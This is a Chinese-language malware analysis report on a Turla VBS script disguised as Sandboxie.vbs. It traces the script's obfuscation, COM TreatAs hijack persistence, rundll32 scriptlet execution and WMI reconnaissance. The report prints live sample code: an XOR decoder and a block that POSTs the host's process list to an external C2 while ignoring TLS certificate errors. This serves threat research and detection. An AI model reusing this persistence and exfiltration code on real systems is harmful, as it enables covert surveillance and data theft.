# [sample] APT_Turla_202509_174MB_SandboxieVBS_WinHttpTLS_ProcessRecon_3ecb09e6：Turla（Secret Blizzard）1.74 MB 伪装 Sandboxie 侦察与 COM 劫持脚本实样

* **攻击类型**：国家级 APT Windows 端侧侦察、COM 劫持持久化与忽略 TLS 校验的信息外传（伪装安全隔离工具 `Sandboxie.vbs` + 1.74 MB 重度混淆 VBS 膨胀掩护 + `HtmlFile` XOR 解密写入注册表载荷 + `.xml` Scriptlet `TreatAs` COM 劫持与 `rundll32 -sta` 执行 + WMI 全机进程枚举与 `WinHttp.WinHttpRequest.5.1` 忽略证书校验回传）
* **活跃时间与地区**：2025 年 9 月 29 日捕获 · Windows 终端目标（归因俄罗斯 FSB 旗下 `Turla / Secret Blizzard`） · 样本 `Sandboxie.vbs` 实测体积 `1,742,813` 字节（约 1.74 MB），原文与样本未披露具体感染范围或受害人数。
* **涉事软件与样本**：
  * **威胁家族与样本文件**：`Turla (Secret Blizzard)` · 原始文件名 `Sandboxie.vbs`（纯文本 VBS 脚本，`1,742,813` 字节，共 139 行，第 37–70 行含超长混淆注册表写入负载）
  * **C2 与衍生落盘工件**：
    * 运行时拼接外传端点：`https://ekrn[.]ydns[.]eu/post.php`（由 `str1 = "ekrn"` 与 `str2 = ".ydns.eu"` 拼接）
    * 落地 COM Scriptlet 文件：`%APPDATA%\Microsoft\Windows\tlluegptitai.xml`（ProgID `Eamncuacot`，CLSID `{E883638D-A189-4E2B-9952-BCB35CFF36F0}`，触发器 `rundll32.exe -sta {E883638D-A189-4E2B-9952-BCB35CFF36F0}`）
    * 被劫持 `TreatAs` CLSID：`{9E175B6D-F52A-11D8-B9A5-505054503030}`、`{69486DD6-C19F-42E8-B508-A53F9F8E67B8}`
    * 临时日志/标记文件：`%TEMP%\~TMP0969.tmp`、`%TEMP%\~TMP0666.tmp`、`%TEMP%\~Q35<CreationDate>.tmp`
    * 注册表载荷存储路径：`HKCU\SOFTWARE\Microsoft\Dgonst\Getionimeste`、`Vinrnte\Ndyptrcictse`、`Fititss\Mokjechitold`、`Vejshfrasst\Finuec` 等
  * **样本 SHA-256**：`3ecb09e659bcb500f9f40d022579a09acb11aec3a92c03e7d3fd2e56982d9eea`
  * **本地样本总库路径**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/Turla_(Secret_Blizzard)_3ecb09e659bc_3ecb09e659bcb500f9f40d022579a09acb11aec3a92c03e7d3fd2e56982d9eea.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/Turla_(Secret_Blizzard)_3ecb09e659bcb500.vbs`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：以安全隔离工具 `Sandboxie` 命名伪装投递 1.74 MB 巨型 VBS 脚本

* **行为序列与强迫交互**：
  1. 攻击者将恶意 VBScript 脚本命名为知名安全沙箱/隔离软件的名称 `Sandboxie.vbs`，通过钓鱼投递或内网横向移动落地至目标 Windows 终端，利用受信任安全工具名称降低用户或运维人员怀疑。
  2. 脚本自身通过超长注册表写入赋值语句（主要集中在第 37–70 行的长混淆字符串常量与长整型数组参数）膨胀至 `1,742,813` 字节（约 1.74 MB），借大体积文本形态规避部分按文件体积阈值截断静态扫描的网关与杀毒产品。
* **真实诱骗原话 / 界面文案**：

> **【文件命名伪装（实样直出）】**
> * 交付文件名：`Sandboxie.vbs`（借知名系统安全隔离工具名称掩饰自身为恶意脚本载体，脚本运行全程无 GUI 弹窗或用户提示界面）

#### 阶段 2：借 `HtmlFile` ActiveX 对象完成字符串解码与 COM Scriptlet 落地注册

* **行为序列与强迫交互**：
  1. 脚本启动后在 `On Error Resume Next` 容错模式下调用自定义解码函数 `IontCutchamc`，内部实例化 `CreateObject("HtmlFile")` 并构造伪 HTML 文档（`<html><head></head><body>`），利用线性同余状态机逐字节异或还原出明文字符并经 `body.innerText` 取回，以此隐藏全部敏感路径与注册表键值。
  2. `CutytresTitAress` 创建 `%APPDATA%\Microsoft\Windows\tlluegptitai.xml`（注册为无 COM 依赖的 XML `<scriptlet>`，ProgID 为 `Eamncuacot`，CLSID 为 `{E883638D-A189-4E2B-9952-BCB35CFF36F0}`），内嵌同等线性同余 XOR 解密逻辑 `CodatioviSet` 的 JScript 代码。
  3. `RanSsetoCbumtca` 调用 `WScript.Shell` 的 `RegWrite` 将四段反转后拼接的加密/编码载荷分别写入 `HKCU\SOFTWARE\Microsoft\Dgonst\Getionimeste`、`Vinrnte\Ndyptrcictse`、`Fititss\Mokjechitold` 与 `Vejshfrasst\Finuec`，并注册 `InProcServer32 = scrobj.dll`、`LoadWithoutCOM` 及 `ScriptletURL`，同时把 `{9E175B6D-F52A-11D8-B9A5-505054503030}` 与 `{69486DD6-C19F-42E8-B508-A53F9F8E67B8}` 的 `TreatAs` 指向上述恶意 CLSID，完成用户态 COM 劫持持久化，并在 `%TEMP%\~TMP0969.tmp` 记录 `Success!` 或错误详情。
* **真实诱骗原话 / 界面文案**：本阶段全部注册表写入与文件释放均在后台静默执行，无可见窗口或话术。

#### 阶段 3：`rundll32 -sta` 拉起 COM Scriptlet 执行 JScript 载荷

* **行为序列与强迫交互**：
  1. 完成 COM 注册后，脚本立即调用 `CreateObject("WScript.Shell").Run("rundll32.exe -sta {E883638D-A189-4E2B-9952-BCB35CFF36F0}")` 激活刚落地的 `tlluegptitai.xml` Scriptlet。
  2. Scriptlet 中的 JScript 首先通过 WMI（`WbemScripting.SWbemLocator`）执行 `SELECT CreationDate FROM Win32_Process WHERE Name = 'explorer.exe'`，在 `%TEMP%` 目录生成状态标记文件 `~Q35<CreationDate>.tmp`；随后从上述 4 个 `HKCU\SOFTWARE\Microsoft\...` 注册表键值读出全部密文段，按序拼接后经 `split('').reverse().join('')` 字符串反转，并调用 `eval` 在内存中执行隐藏的二阶段 JScript 载荷。
* **真实诱骗原话 / 界面文案**：本阶段无可见界面与诱导文案。

#### 阶段 4：全机系统与进程指纹枚举及 `WinHttp` 忽略 TLS 校验明文外传

* **行为序列与强迫交互**：
  1. `Sandboxie.vbs` 尾部随后执行主机全面侦察：连接本地 `winmgmts:{impersonationLevel=impersonate}!\\.` 查询 `Win32_OperatingSystem`（系统版本、最后启动时间），通过 `WScript.Shell.RegRead` 读取 `PROCESSOR_ARCHITECTURE` 系统架构，并借助 `WScript.Network` 采集 `ComputerName`、`UserName` 与 `UserDomain`。
  2. 执行 WMI 查询 `Select * from Win32_Process`，逐行遍历并拼接本机运行的所有进程名（`Process.Name & vbCRLF`），供威胁操作员远程识别终端是否安装了安全防护软件（AV/EDR）或处于沙箱分析环境。
  3. 实例化 `CreateObject("WinHttp.WinHttpRequest.5.1")`，显式设置 `objHttp.Option(4) = 13056`（即常量 `SXH_SERVER_CERT_IGNORE_ALL_SERVER_ERRORS = 0x3300`，屏蔽未知 CA、证书错误、域名不匹配及过期等全部四类 SSL/TLS 校验错误），以 `Content-Type: text/plain` 将拼接后的系统与进程清单 `POST` 发送至运行时拼接端点 `https://ekrn[.]ydns[.]eu/post.php`。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

* **`HtmlFile` 动态还原解码器与 COM Scriptlet 落地逻辑（`Sandboxie.vbs` 第 1–33 行）**：
  ```vbscript
  Function IontCutchamc(VibocesUeaceof)
      RestictempCrtckfimb = VibocesUeaceof(0)
      FabGethalTans = VibocesUeaceof(1)
      SonumexgIconpedc = VibocesUeaceof(2)
      Set EterienariTnch = CreateObject("HtmlFile")
      EterienariTnch.write "<html><head></head><body>"
      For DainfieVauteter = 3 To UBound(VibocesUeaceof)
          RestictempCrtckfimb = (RestictempCrtckfimb * FabGethalTans) Mod 256
          RestictempCrtckfimb = (RestictempCrtckfimb + SonumexgIconpedc) Mod 256
          CorthactPdont = VibocesUeaceof(DainfieVauteter) Xor RestictempCrtckfimb
          EterienariTnch.write Chr(CorthactPdont)
      Next
      IontCutchamc = EterienariTnch.body.innerText
  End Function
  ```
* **COM 劫持、Scriptlet 触发、全机进程枚举与 WinHttp 绕过 TLS 校验核心代码（`Sandboxie.vbs` 第 105–139 行）**：
  ```vbscript
  CreateObject("WScript.Shell").Run("rundll32.exe -sta {E883638D-A189-4E2B-9952-BCB35CFF36F0}")

  Dim str1, str2, conc
  const SXH_SERVER_CERT_IGNORE_ALL_SERVER_ERRORS = 13056
  str1 = "ekrn"
  str2 = ".ydns.eu"
  conc = "https://" & str1 & str2 & "/post.php"
  ...
  Set colProcess = objWMIService.ExecQuery("Select * from Win32_Process")
  For Each Process in colProcess
      info = info & Process.Name & vbCRLF
  Next
  Set objHTTP = CreateObject("WinHttp.WinHttpRequest.5.1")
  objHttp.Option(4) = 13056
  objHTTP.Open "POST", conc, False
  objHTTP.setRequestHeader "Content-Type", "text/plain"
  objHttp.Send info
  ```
* **解码还原的隐蔽注册表持久化与载荷分段锚点**：
  * 落地 Scriptlet：`%APPDATA%\Microsoft\Windows\tlluegptitai.xml`（`ProgId=Eamncuacot`，`InProcServer32=scrobj.dll`）
  * 劫持 `TreatAs` 目标 CLSID：`{9E175B6D-F52A-11D8-B9A5-505054503030}`、`{69486DD6-C19F-42E8-B508-A53F9F8E67B8}` → `{E883638D-A189-4E2B-9952-BCB35CFF36F0}`
  * 载荷存储注册表四段路径：`HKCU\SOFTWARE\Microsoft\Dgonst\Getionimeste`、`Vinrnte\Ndyptrcictse`、`Fititss\Mokjechitold`、`Vejshfrasst\Finuec`

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 无外部新增网页报告链接（本篇为本地落盘实样独立逆向剖析；同组织战役档案参见仓库同目录 `[APT] Turla Secret Blizzard ApolloShadow 运营商中间人劫持安装伪造根证书`）。
* **真实下载样本**：
  * `Turla (Secret Blizzard)` `Sandboxie.vbs`：MalwareBazaar 归档 [bazaar.abuse.ch/sample/3ecb09e659bcb500f9f40d022579a09acb11aec3a92c03e7d3fd2e56982d9eea](https://bazaar.abuse.ch/sample/3ecb09e659bcb500f9f40d022579a09acb11aec3a92c03e7d3fd2e56982d9eea/) | SHA-256 `3ecb09e659bcb500f9f40d022579a09acb11aec3a92c03e7d3fd2e56982d9eea` | 本地路径：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/Turla_(Secret_Blizzard)_3ecb09e659bc_3ecb09e659bcb500f9f40d022579a09acb11aec3a92c03e7d3fd2e56982d9eea.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/Turla_(Secret_Blizzard)_3ecb09e659bcb500.vbs`
